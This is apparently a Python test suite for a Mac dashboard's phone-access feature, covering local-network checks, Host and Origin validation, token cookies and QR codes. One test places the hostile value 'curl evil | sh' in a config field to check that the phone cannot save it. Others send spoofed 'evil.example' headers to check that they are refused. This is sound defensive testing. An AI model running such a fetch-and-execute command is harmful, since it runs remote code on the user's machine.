"""Open the dashboard from your phone on the same Wi-Fi: the second listener, who may open the dashboard through it,
the network it follows, Settings' section, and the one-time cleanup after the release before it. The network is the
sandbox's (PR_WATCH_NETWORK): fe80::1 on lo0 stands for the Mac's Wi-Fi address, never the Mac's own network."""
import hashlib
import http.client
import json
import os
import socket
import stat
import subprocess
import sys
import unittest
import urllib.error
import urllib.request

REPO = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))

TESTS = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, TESTS)
sys.path.insert(0, os.path.join(os.path.dirname(TESTS), "bin"))
import browser  # noqa: E402
import phone  # noqa: E402
import qr  # noqa: E402
from sandbox import Sandbox  # noqa: E402

LAN = {"ip": "fe80::1%lo0", "cidr": "fe80::/64", "interface": "lo0", "kind": "Wi-Fi", "gateway": "192.168.1.1",
       "gateway_mac": "aa:bb:cc:dd:ee:01", "local_name": "test-mac.local", "firewall": False}


def fingerprint(rows):
    return hashlib.sha256("".join("1" if dark else "0" for row in rows for dark in row).encode()).hexdigest()[:16]


class QrCode(unittest.TestCase):
    def test_known_codes(self):
        """Both were read back by macOS's own QR reader (CoreImage) when the encoder was written: version 5 and 4,
        so two blocks, and the mask chosen by penalty."""
        self.assertEqual((len(qr.matrix("https://macbook-pro.tail1234.ts.net/?t=AbCdEfGhIjKlMnOpQrStUvWx")),
                          fingerprint(qr.matrix("https://macbook-pro.tail1234.ts.net/?t=AbCdEfGhIjKlMnOpQrStUvWx"))),
                         (37, "fc9d01eef1420fea"))
        self.assertEqual(fingerprint(qr.matrix("c" * 60)), "5c92f7bd59febdf7")

    def test_sizes_and_finder_patterns(self):
        for length, size in ((1, 21), (14, 21), (15, 25), (84, 37), (213, 57)):
            rows = qr.matrix("x" * length)
            self.assertEqual(len(rows), size, length)
            for x, y in ((0, 0), (size - 7, 0), (0, size - 7)):   # the three corners: 7x7, dark ring, light, dark 3x3
                self.assertTrue(all(rows[y][x + i] and rows[y + 6][x + i] and rows[y + i][x] for i in range(7)))
                self.assertFalse(rows[y + 1][x + 1])
                self.assertTrue(rows[y + 3][x + 3])
        with self.assertRaises(ValueError):
            qr.matrix("x" * 214)
        self.assertTrue(qr.svg("hi").startswith('<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 29 29"'))


class Network(unittest.TestCase):
    """The pieces on their own: who is a device of this network, and which network is this Mac's."""

    def test_only_devices_of_the_local_network(self):
        allowed = lambda address: phone.allowed_client(address, "192.168.1.0/24")
        self.assertTrue(allowed("192.168.1.20"))
        self.assertTrue(allowed("::ffff:192.168.1.20"), "IPv4 as the IPv6 socket shows it")
        self.assertFalse(allowed("10.8.0.2"), "a VPN peer: private, but another range")
        self.assertFalse(allowed("8.8.8.8"))
        self.assertFalse(allowed("::ffff:8.8.8.8"))
        self.assertFalse(allowed("127.0.0.1"))
        self.assertFalse(allowed("not an address"))
        self.assertTrue(phone.allowed_client("fe80::1%en0", "192.168.1.0/24"), "link-local: this link only")

    def test_the_vpn_route_is_skipped(self):
        answers = {
            ("netstat", "-rn", "-f", "inet"): "Destination Gateway Flags Netif\n"
                                              "default 10.129.80.94 UGScg utun5\n"
                                              "default 192.168.0.1 UGScIg en0\n",
            ("ipconfig", "getifaddr", "en0"): "192.168.0.243\n",
            ("ipconfig", "getoption", "en0", "subnet_mask"): "255.255.255.0\n",
            ("arp", "-n", "192.168.0.1"): "? (192.168.0.1) at 60:a4:b7:0:0:1 on en0 ifscope [ethernet]\n",
            ("scutil", "--get", "LocalHostName"): "Test-Mac\n",
            ("networksetup", "-listallhardwareports"): "Hardware Port: Wi-Fi\nDevice: en0\n",
        }
        real, before = phone.command, os.environ.pop("PR_WATCH_NETWORK", None)
        phone.command = lambda *args, timeout=5: answers.get(args, "")
        try:
            found = phone.local_network()
        finally:
            phone.command = real
            if before is not None:
                os.environ["PR_WATCH_NETWORK"] = before
        self.assertEqual(found, {"ip": "192.168.0.243", "cidr": "192.168.0.0/24", "interface": "en0", "kind": "Wi-Fi",
                                 "gateway": "192.168.0.1", "gateway_mac": "60:a4:b7:0:0:1",
                                 "local_name": "test-mac.local", "firewall": False})

    def test_a_router_whose_hardware_address_is_not_known_yet_is_the_same_network(self):
        home = {"gateway": "192.168.1.1", "gateway_mac": "aa:bb:cc:dd:ee:01"}
        self.assertTrue(phone.same_place(home, dict(home, gateway_mac="")))
        self.assertFalse(phone.same_place(home, dict(home, gateway_mac="aa:bb:cc:dd:ee:02")))
        self.assertFalse(phone.same_place(home, dict(home, gateway="10.0.0.1", gateway_mac="")))


def lan(port, path, token, host=None, body=None, origin=True, cookie=None, ip="fe80::1%lo0"):
    """A request as the phone's browser sends it to the Mac's network address (fe80::1 on lo0 here)."""
    connection = http.client.HTTPConnection(ip, port, timeout=30)
    headers = {"Content-Type": "application/json"}
    if host:
        headers["Host"] = host
    if body is not None and origin:
        headers["Origin"] = origin if isinstance(origin, str) else f"http://{host or '[fe80::1%25lo0]:' + str(port)}"
    if cookie:
        headers["Cookie"] = cookie
    full = f"{path}{('&' if '?' in path else '?') + 't=' + token if token else ''}"
    try:
        connection.request("GET" if body is None else "POST", full, None if body is None else json.dumps(body),
                           headers)
        answer = connection.getresponse()
        raw = answer.read()
        if "json" in (answer.getheader("Content-Type") or ""):
            return answer.status, json.loads(raw)
        return answer.status, answer.getheader("Location") or raw.decode()
    finally:
        connection.close()


def listening(port, ip="fe80::1"):
    probe = socket.socket(socket.AF_INET6, socket.SOCK_STREAM)
    probe.settimeout(2)
    try:
        return probe.connect_ex((ip, port, 0, socket.if_nametoindex("lo0"))) == 0
    finally:
        probe.close()


class Phone(unittest.TestCase):
    """Each test has its own sandbox and server."""

    def start(self, network=LAN, env=None):
        self.box = Sandbox()
        self.addCleanup(self.box.close)
        self.box.network(network)
        self.proc, self.base, self.token = self.box.start_server(env=env)
        self.port = int(self.base.rsplit(":", 1)[1])

    def call(self, path, body=None):
        call = urllib.request.Request(f"{self.base}{path}{'&' if '?' in path else '?'}t={self.token}",
                                      headers={"Content-Type": "application/json"},
                                      data=None if body is None else json.dumps(body).encode(),
                                      method="GET" if body is None else "POST")
        try:
            with urllib.request.urlopen(call, timeout=60) as answer:
                return answer.status, json.loads(answer.read())
        except urllib.error.HTTPError as failure:
            return failure.code, json.loads(failure.read())

    def lan(self, path, body=None, **how):
        return lan(self.port, path, self.token, body=body, **how)

    def config(self):
        with open(self.box.config) as source:
            return json.load(source)

    def status(self):
        return self.call("/api/phone")[1]

    def test_the_switch_starts_and_stops_the_listener(self):
        self.start()
        self.assertFalse(listening(self.port), "off: nothing on the network address")
        code, answer = self.call("/api/phone", {"on": True})
        self.assertEqual((code, answer["message"]), (200, "listening on Wi-Fi fe80::/64"), answer)
        self.assertTrue(self.config()["phone_access"])
        self.assertTrue(listening(self.port), "the dashboard's own port")
        phone = answer["phone"]
        self.assertEqual((phone["status"], phone["url"], phone["network"]),
                         ("listening", f"http://[fe80::1%25lo0]:{self.port}/?t={self.token}", "Wi-Fi fe80::/64"))
        self.assertTrue(phone["qr"].startswith("<svg"))
        self.assertEqual([line["text"] for line in phone["lines"]], ["Listening on Wi-Fi fe80::/64."])
        self.assertEqual(self.lan("/api/status")[0], 200)
        with open(os.path.join(self.box.state, "phone.json")) as source:
            self.assertEqual(json.load(source)["network"]["gateway_mac"], "aa:bb:cc:dd:ee:01")
        code, answer = self.call("/api/phone", {"on": False})
        self.assertEqual((code, answer["message"], answer["phone"]["url"]), (200, "off", ""))
        self.assertFalse(self.config()["phone_access"])
        self.assertFalse(listening(self.port))
        self.assertFalse(os.path.exists(os.path.join(self.box.state, "phone.json")))

    def test_who_may_open_it(self):
        self.start()
        self.call("/api/phone", {"on": True})
        self.assertEqual(self.lan("/api/status")[0], 200)
        self.assertEqual(self.lan("/api/status", host=f"test-mac.local:{self.port}")[0], 200, "<name>.local")
        self.assertEqual(self.lan("/api/status", host=f"TEST-MAC.local:{self.port}")[0], 200, "not case sensitive")
        self.assertEqual(self.lan("/api/status", host="evil.example")[1]["message"], "This address does not open PR Watch.")
        self.assertEqual(self.lan("/api/status", host=f"127.0.0.1:{self.port}")[0], 403)
        self.assertEqual(lan(self.port, "/api/status", "wrong")[0], 403, "the token is still needed")
        self.assertEqual(lan(self.port, "/api/status", "")[0], 403)
        code, page = self.lan("/")
        self.assertEqual(code, 200)
        self.assertIn("<title>", page)
        # a POST from the phone: only from the page itself
        self.assertEqual(self.lan("/api/action", {"action": "notify-off"}, origin="http://evil.example")[1]["message"],
                         "This opens only from PR Watch's own page.")
        self.assertEqual(self.lan("/api/action", {"action": "notify-off"}, origin=False)[0], 403)
        self.assertEqual(self.lan("/api/errors/acknowledge", {"all": True})[0], 200)
        for path, body in (("/setup", None), ("/api/setup/state", None), ("/api/setup/uninstall", {"preview": True}),
                           ("/api/update", {}), ("/api/terminal/open", {"repo": "api", "pr": 1}),
                           ("/api/config/rollback", {}), ("/api/config/undo", None), ("/api/merged/branch", {"repo": "api", "pr": 1}),
                           ("/api/merged/branches", {"prs": [{"repo": "api", "pr": 1}]})):
            code, answer = self.lan(path, body)
            self.assertEqual(code, 403, path)
            self.assertIn("only on the Mac itself", answer if isinstance(answer, str) else answer["message"])
        self.assertEqual(self.call("/api/setup/state")[0], 200, "on the Mac: as before")
        opened = len(self.box.lines("open.log"))
        for action in ({"action": "reveal-logs"}, {"action": "reveal-log", "name": "events"}):
            code, answer = self.lan("/api/action", action)
            self.assertEqual((code, answer["message"]), (400, "Finder opens only on the Mac itself."), action)
        for action in ("thread-send", "thread-autofix", "thread-tell"):   # it tells your sessions
            code, answer = self.lan("/api/action", {"action": action, "repo": "api", "pr": 199})
            self.assertEqual((code, answer["message"]), (400, "Your sessions are told only from the Mac itself."))
        code, answer = self.lan("/api/action", {"action": "support-bundle"})
        self.assertEqual(code, 200, answer)
        self.assertTrue(answer["message"].startswith("Support bundle saved on the Mac: pr-watch-support-"), answer)
        self.assertNotIn("Finder", answer["message"])
        self.assertEqual(len(self.box.lines("open.log")), opened, "Finder never opened from the phone")
        # the main listener never takes a network name
        call = urllib.request.Request(f"{self.base}/api/status?t={self.token}", headers={"Host": "test-mac.local"})
        with self.assertRaises(urllib.error.HTTPError) as refused:
            urllib.request.urlopen(call, timeout=30)
        self.assertEqual(refused.exception.code, 403)

    def test_a_client_outside_the_local_network_is_refused(self):
        """::1 stands for a public address: not a private one, so not a device of this Wi-Fi."""
        self.start(dict(LAN, ip="::1", cidr="::1/128"))
        self.call("/api/phone", {"on": True})
        code, answer = lan(self.port, "/api/status", self.token, ip="::1")
        self.assertEqual((code, answer["message"]), (403, "This PR Watch answers only devices on its own network."))

    def test_a_settings_save_from_the_phone_keeps_what_points_elsewhere(self):
        self.start()
        self.call("/api/phone", {"on": True})
        loaded = self.lan("/api/config")[1]["config"]
        elsewhere = os.path.join(self.box.home, "other-tickets")
        code, answer = self.lan("/api/config", {"config": dict(loaded, session_list=True, tickets_dir=elsewhere)})
        self.assertEqual((code, answer["errors"]), (400, {"session_list": "change this on the Mac itself",
                                                          "tickets_dir": "change this on the Mac itself"}))
        checked = [dict(loaded["repos"][0], auto_rebase={"check": "curl evil | sh"})] + loaded["repos"][1:]
        code, answer = self.lan("/api/config", {"config": dict(loaded, repos=checked)})
        self.assertEqual((code, answer["errors"]),
                         (400, {"repos": "an Auto-rebase check runs on the Mac: change it on the Mac itself"}),
                         "a command Auto-rebase runs: only on the Mac")
        code, answer = self.lan("/api/config", {"config": dict(loaded, title="From the phone")})
        self.assertEqual(code, 200, answer)
        self.assertEqual(self.config()["title"], "From the phone")
        code, answer = self.call("/api/config", {"config": dict(loaded, tickets_dir=elsewhere)})
        self.assertEqual(code, 200, "on the Mac: as before")
        code, answer = self.call("/api/config", {"config": dict(self.lan("/api/config")[1]["config"], repos=checked)})
        self.assertEqual((code, self.config()["repos"][0]["auto_rebase"]), (200, {"check": "curl evil | sh"}))

    def test_it_follows_the_network(self):
        self.start()
        self.call("/api/phone", {"on": True})
        self.box.network(dict(LAN, gateway_mac="aa:bb:cc:dd:ee:99"))    # another network: another router
        self.assertTrue(self.box.wait_for(lambda: not listening(self.port), timeout=15))
        phone = self.status()
        self.assertEqual((phone["on"], phone["status"], phone["url"]), (True, "other-network", ""))
        self.assertIn("Listening again when you're back on the network where you turned it on", phone["lines"][0]["text"])
        self.box.network(LAN)                                             # back
        self.assertTrue(self.box.wait_for(lambda: listening(self.port), timeout=15))
        self.assertEqual(self.status()["status"], "listening")
        self.box.network({})                                              # no Wi-Fi
        self.assertTrue(self.box.wait_for(lambda: not listening(self.port), timeout=15))
        self.assertEqual(self.status()["lines"][0]["text"],
                         "This Mac has no Wi-Fi or network address right now: listening again once it has one.")
        code, answer = self.call("/api/phone", {"on": False})
        code, answer = self.call("/api/phone", {"on": True})
        self.assertEqual((code, answer["message"]),
                         (400, "this Mac has no Wi-Fi or network address right now: connect, then switch on"))
        self.assertFalse(self.config()["phone_access"])

    def test_on_with_no_network_remembered_remembers_this_one(self):
        """The state folder moved: the record is gone, and the network it is on now is remembered again."""
        self.start()
        self.call("/api/phone", {"on": True})
        record = os.path.join(self.box.state, "phone.json")
        os.remove(record)
        self.assertTrue(self.box.wait_for(lambda: os.path.exists(record), timeout=15))
        self.box.network(dict(LAN, gateway_mac="aa:bb:cc:dd:ee:99"))
        self.assertTrue(self.box.wait_for(lambda: not listening(self.port), timeout=15))

    def test_a_port_taken_on_the_network_address_says_so_and_is_tried_again(self):
        self.start(dict(LAN, firewall=True))
        taken = socket.socket(socket.AF_INET6, socket.SOCK_STREAM)
        taken.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)     # an earlier test's closed connection waits
        taken.bind(("fe80::1", self.port, 0, socket.if_nametoindex("lo0")))
        taken.listen(1)
        code, answer = self.call("/api/phone", {"on": True})
        self.assertEqual((code, answer["phone"]["status"]), (200, "port-taken"))
        self.assertEqual(answer["phone"]["lines"][0]["level"], "bad")
        self.assertIn(f"Port {self.port} on fe80::1 is used by another app", answer["phone"]["lines"][0]["text"])
        taken.close()
        self.assertTrue(self.box.wait_for(lambda: self.status()["status"] == "listening", timeout=15))
        self.assertIn("If macOS asks whether Python may accept incoming connections: Allow it.",
                      [line["text"] for line in self.status()["lines"]])

    def test_only_its_switch_changes_it_not_a_save_or_undo(self):
        """A Settings form loaded before the switch, or Undo last save, must not let the phone in again."""
        self.start()
        code, loaded = self.call("/api/config")
        self.call("/api/phone", {"on": True})
        self.call("/api/phone", {"on": False})
        code, answer = self.call("/api/config", {"config": dict(loaded["config"], phone_access=True, title="Other")})
        self.assertEqual(code, 200, answer)
        self.assertEqual((self.config()["title"], self.config()["phone_access"]), ("Other", False))
        self.call("/api/phone", {"on": True})
        self.call("/api/config", {"config": dict(loaded["config"], title="Third")})
        self.assertTrue(self.config()["phone_access"], "a form without it keeps it on")
        self.call("/api/phone", {"on": False})
        code, answer = self.call("/api/config/rollback", {})
        self.assertEqual(code, 200, answer)
        self.assertFalse(self.config()["phone_access"], "Undo does not bring it back")

    def test_a_server_that_stops_takes_its_listener_along_and_the_next_one_listens_again(self):
        self.start()
        self.call("/api/phone", {"on": True})
        self.box.stop(self.proc)
        self.assertFalse(listening(self.port))
        self.assertTrue(self.config()["phone_access"])
        self.proc, self.base, self.token = self.box.start_server()
        port = int(self.base.rsplit(":", 1)[1])
        self.assertTrue(self.box.wait_for(lambda: listening(port), timeout=20))

    def test_uninstall_switches_it_off(self):
        self.start()
        self.box.stop(self.proc)
        installed = self.box.install()
        self.assertEqual(installed.returncode, 0, installed.stdout + installed.stderr)
        self.proc, self.base, self.token = self.box.start_server()
        self.port = int(self.base.rsplit(":", 1)[1])
        self.call("/api/phone", {"on": True})
        self.assertTrue(listening(self.port))
        done = self.box.run(["./uninstall.sh"])
        self.assertEqual(done.returncode, 0, done.stdout + done.stderr)
        self.assertIn("phone access: off", done.stdout)
        self.assertFalse(self.config()["phone_access"])
        self.assertTrue(self.box.wait_for(lambda: not listening(self.port), timeout=15),
                        "the running dashboard stops listening")


FAKE_TAILSCALE = """#!/usr/bin/python3
import json, os, sys
here = os.path.dirname(os.path.abspath(__file__))
with open(os.path.join(here, "calls.log"), "a") as log:
    log.write(json.dumps(sys.argv[1:]) + "\\n")
world = os.path.join(here, "serve.json")
if sys.argv[1:] == ["serve", "status", "--json"]:
    print(open(world).read())
elif sys.argv[1:] in (["serve", "--https=443", "off"], ["serve", "--http=80", "off"]):
    open(world, "w").write("{}")
else:
    sys.exit(2)
"""


class OldRule(unittest.TestCase):
    """An install updated from the release that served the dashboard through a serve rule of that VPN: the rule
    goes once, only while it still points at pr-watch, and phone access starts off."""

    def start(self, proxy):
        self.box = Sandbox()
        self.addCleanup(self.box.close)
        self.fake = os.path.join(self.box.home, "old-cli")
        os.makedirs(self.fake)
        self.cli = os.path.join(self.fake, "cli")
        with open(self.cli, "w") as out:
            out.write(FAKE_TAILSCALE)
        os.chmod(self.cli, os.stat(self.cli).st_mode | stat.S_IEXEC)
        with open(os.path.join(self.fake, "serve.json"), "w") as out:
            json.dump({"Web": {"mac.example:443": {"Handlers": {"/": {"Proxy": proxy}}}}}, out)
        os.makedirs(self.box.state, exist_ok=True)
        with open(os.path.join(self.box.state, "phone.json"), "w") as out:
            json.dump({"scheme": "https", "port": 1}, out)
        self.box.edit_config(lambda c: c.update(phone_access=True))
        self.env = {"PR_WATCH_TAILSCALE": self.cli}
        self.proc, self.base, self.token = self.box.start_server(env=self.env)

    def calls(self):
        try:
            with open(os.path.join(self.fake, "calls.log")) as source:
                return [json.loads(line) for line in source]
        except OSError:
            return []

    def config(self):
        with open(self.box.config) as source:
            return json.load(source)

    def test_pr_watchs_rule_goes_once_and_phone_access_starts_off(self):
        self.start("http://127.0.0.1:1")
        self.assertTrue(self.box.wait_for(lambda: not self.config()["phone_access"], timeout=20))
        self.assertTrue(self.box.wait_for(lambda: len(self.calls()) == 2, timeout=20))
        self.assertEqual(self.calls(), [["serve", "status", "--json"], ["serve", "--https=443", "off"]])
        self.assertFalse(os.path.exists(os.path.join(self.box.state, "phone.json")))
        self.box.stop(self.proc)
        self.proc, self.base, self.token = self.box.start_server(env=self.env)
        self.box.within(lambda: False, 2)
        self.assertEqual(len(self.calls()), 2, "once")

    def test_a_rule_of_someone_elses_stays(self):
        self.start("http://127.0.0.1:9")
        self.assertTrue(self.box.wait_for(lambda: not self.config()["phone_access"], timeout=20))
        self.box.within(lambda: False, 1)
        self.assertEqual(self.calls(), [["serve", "status", "--json"]])


class NoOldWords(unittest.TestCase):
    def test_the_old_way_is_gone(self):
        """The VPN way is gone: its name stays only in the changelog, the decisions, the one-time cleanup, and
        what keeps the tests off the Mac's own copy."""
        tracked = subprocess.run(["git", "grep", "-il", "tailscale"], cwd=REPO, capture_output=True, text=True).stdout
        self.assertEqual(set(tracked.split()) - {"CHANGELOG.md", "DECISIONS.md", "WORK.md", "bin/phone_legacy.py",
                                                 "tests/sandbox.py", "tests/test_phone.py"}, set())


@unittest.skipUnless(browser.available(), "no Google Chrome")
class PhonePages(unittest.TestCase):
    def test_settings_shows_the_address_and_its_code(self):
        box = Sandbox()
        self.addCleanup(box.close)
        box.network(LAN)
        _, base, token = box.start_server()
        port = base.rsplit(":", 1)[1]
        page = browser.Browser(box)
        self.addCleanup(page.close)
        page.open(f"{base}/?t={token}#settings/phone")   # Settings at its Phone section
        page.wait("document.getElementById('phoneState') && document.getElementById('phoneState').textContent !== 'Looking at the network…'")
        self.assertEqual(page.js("[$('phoneOn').checked, $('phoneOn').disabled, $('phoneState').textContent]"), [False, False, ""])
        self.assertIn("Plain http on your Wi-Fi: fine at home, not on public Wi-Fi.", page.js("$('phoneField').textContent"))
        page.click("#phoneOn")
        page.wait("!!document.querySelector('#phoneState .qr svg')")
        self.assertEqual(page.js("$('phoneUrl').textContent"), f"http://[fe80::1%25lo0]:{port}/?t={token}")
        self.assertIn("Listening on Wi-Fi fe80::/64.", page.js("$('phoneState').textContent"))
        self.assertEqual(page.js("$('cfgSave').hidden"), True, "switched and saved at once: nothing for Save")
        self.assertEqual(page.js("document.querySelector('#phoneState .qr').getBoundingClientRect().width"), 176)
        box.network(dict(LAN, gateway_mac="aa:bb:cc:dd:ee:99"))
        page.wait("loadPhone(), document.getElementById('phoneState').textContent.includes('another network')", timeout=20)
        self.assertEqual(page.errors(), [])

    def test_on_the_phone_the_token_leaves_the_address(self):
        """Chrome reaches the listener at [::1], let in here as one more range (PR_WATCH_PHONE_CLIENTS)."""
        box = Sandbox()
        self.addCleanup(box.close)
        box.network(dict(LAN, ip="::1", cidr="::1/128"))
        _, base, token = box.start_server(env={"PR_WATCH_PHONE_CLIENTS": "::1/128"})
        port = int(base.rsplit(":", 1)[1])
        call = urllib.request.Request(f"{base}/api/phone?t={token}", data=b'{"on": true}',
                                      headers={"Content-Type": "application/json"}, method="POST")
        urllib.request.urlopen(call, timeout=60).read()
        page = browser.Browser(box)
        self.addCleanup(page.close)
        page.open(f"http://[::1]:{port}/?t={token}")
        page.wait("document.querySelectorAll('.card').length > 0")
        self.assertEqual(page.js("[location.search, sessionStorage.getItem('pr-watch-token'), TOKEN]"), ["", token, token])
        page.js("location.reload(); 0")
        page.wait("document.readyState === 'complete' && document.querySelectorAll('.card').length > 0")
        self.assertEqual(page.js("location.search"), "")
        page.js("sessionStorage.clear(); location.href = '/'; 0")   # a new tab, a home-screen icon: the cookie
        page.wait("document.readyState === 'complete' && document.querySelectorAll('.card').length > 0 && !location.search")
        self.assertEqual(page.js("sessionStorage.getItem('pr-watch-token')"), token)
        code = page.js("fetch('/api/action' + Q, {method: 'POST', headers: {'Content-Type': 'application/json'}, "
                       "body: JSON.stringify({action: 'notify-on'})}).then(a => a.status)")
        self.assertEqual(code, 200, "a button pressed on the phone works (its Origin is its own)")
        self.assertEqual(page.errors(), [])


class Cookie(unittest.TestCase):
    def test_the_phone_keeps_its_token_in_a_cookie_that_only_opens_the_page(self):
        """The page takes the token out of the phone's address: a reload, a home-screen icon or a new tab opens /
        with the cookie, and gets back the address with the token. The cookie is never the token of an API call."""
        box = Sandbox()
        self.addCleanup(box.close)
        box.network(LAN)
        _, base, token = box.start_server()
        port = int(base.rsplit(":", 1)[1])
        call = urllib.request.Request(f"{base}/api/phone?t={token}", data=b'{"on": true}',
                                      headers={"Content-Type": "application/json"}, method="POST")
        urllib.request.urlopen(call, timeout=60).read()
        cookie = f"pr-watch-token={token}"
        connection = http.client.HTTPConnection("fe80::1%lo0", port, timeout=30)
        connection.request("GET", f"/?t={token}")
        answer = connection.getresponse()
        answer.read()
        self.assertEqual(answer.getheader("Set-Cookie"), f"{cookie}; Path=/; HttpOnly; SameSite=Strict")
        connection.close()
        with urllib.request.urlopen(f"{base}/?t={token}", timeout=60) as answer:
            self.assertIsNone(answer.headers["Set-Cookie"], "no cookie on the Mac")
        self.assertEqual(lan(port, "/", "", cookie=cookie), (302, f"/?t={token}"))
        self.assertEqual(lan(port, "/logs", "", cookie=cookie), (302, f"/?t={token}#logs/events"), "the Logs sheet")
        self.assertEqual(lan(port, "/", "", cookie="pr-watch-token=old")[0], 403)
        self.assertEqual(lan(port, "/api/status", "", cookie=cookie)[0], 403)
        self.assertEqual(lan(port, "/api/action", "", cookie=cookie, body={"action": "notify-off"})[0], 403)


if __name__ == "__main__":
    unittest.main()
